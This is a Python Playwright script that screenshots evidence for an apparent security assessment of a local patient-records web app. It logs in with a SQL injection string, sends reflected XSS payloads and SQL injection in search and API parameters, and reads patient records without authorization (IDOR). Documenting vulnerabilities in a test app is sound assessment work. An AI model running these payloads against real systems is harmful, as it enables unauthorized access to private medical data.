#!/usr/bin/env python3
"""
Capture remaining screenshots for security assessment
"""

from playwright.sync_api import sync_playwright
import time

def capture_remaining_screenshots():
    """Capture remaining screenshots with proper authentication"""

    with sync_playwright() as p:
        # Launch browser
        browser = p.chromium.launch(headless=True)
        context = browser.new_context(viewport={'width': 1920, 'height': 1080})
        page = context.new_page()

        print("📸 Capturing remaining screenshots...")

        # First, authenticate with SQL injection
        print("Authenticating with SQL injection...")
        page.goto("http://localhost:5002/login")
        page.fill('input[name="username"]', "admin' OR '1'='1'--")
        page.fill('input[name="password"]', "anything")
        page.click('button[type="submit"]')
        time.sleep(2)

        # 6. Search page (authenticated)
        try:
            print("6. Capturing search page...")
            page.goto("http://localhost:5002/search")
            time.sleep(1)
            page.screenshot(path="evidence/screenshots/06_search_page_authenticated.png", full_page=True)
            print("   ✅ Saved: 06_search_page_authenticated.png")
        except Exception as e:
            print(f"   ⚠️  Failed: {e}")

        # 7. XSS via URL parameter (GET method)
        try:
            print("7. Capturing XSS via URL parameter...")
            page.goto("http://localhost:5002/search?q=<script>alert('XSS')</script>")
            time.sleep(1)
            page.screenshot(path="evidence/screenshots/07_xss_reflected.png", full_page=True)
            print("   ✅ Saved: 07_xss_reflected.png")
        except Exception as e:
            print(f"   ⚠️  Failed: {e}")

        # 8. XSS with img tag
        try:
            print("8. Capturing XSS with img tag...")
            page.goto("http://localhost:5002/search?q=<img+src%3Dx+onerror%3Dalert('XSS')>")
            time.sleep(1)
            page.screenshot(path="evidence/screenshots/08_xss_img_tag.png", full_page=True)
            print("   ✅ Saved: 08_xss_img_tag.png")
        except Exception as e:
            print(f"   ⚠️  Failed: {e}")

        # 9. SQL injection in search
        try:
            print("9. Capturing SQL injection in search...")
            page.goto("http://localhost:5002/search?q=' OR '1'='1")
            time.sleep(1)
            page.screenshot(path="evidence/screenshots/09_search_sqli.png", full_page=True)
            print("   ✅ Saved: 09_search_sqli.png")
        except Exception as e:
            print(f"   ⚠️  Failed: {e}")

        # 10. Open API endpoint in new page
        try:
            print("10. Capturing unauthenticated API access...")
            api_page = context.new_page()
            api_page.goto("http://localhost:5002/api/patients")
            time.sleep(1)
            api_page.screenshot(path="evidence/screenshots/10_api_no_auth.png", full_page=True)
            print("   ✅ Saved: 10_api_no_auth.png")
        except Exception as e:
            print(f"   ⚠️  Failed: {e}")

        # 11. API with SQL injection
        try:
            print("11. Capturing API SQL injection...")
            api_page2 = context.new_page()
            api_page2.goto("http://localhost:5002/api/search?q=' OR '1'='1")
            time.sleep(1)
            api_page2.screenshot(path="evidence/screenshots/11_api_sqli.png", full_page=True)
            print("   ✅ Saved: 11_api_sqli.png")
        except Exception as e:
            print(f"   ⚠️  Failed: {e}")

        # 12. IDOR accessing patient 10
        try:
            print("12. Capturing IDOR patient 10...")
            page.goto("http://localhost:5002/patient/10")
            time.sleep(1)
            page.screenshot(path="evidence/screenshots/12_idor_patient_10.png", full_page=True)
            print("   ✅ Saved: 12_idor_patient_10.png")
        except Exception as e:
            print(f"   ⚠️  Failed: {e}")

        # Close browser
        browser.close()

        print("\n✅ Screenshot capture complete!")
        print("📁 Screenshots saved to: evidence/screenshots/")

if __name__ == "__main__":
    try:
        capture_remaining_screenshots()
    except Exception as e:
        print(f"❌ Error: {e}")
        import traceback
        traceback.print_exc()
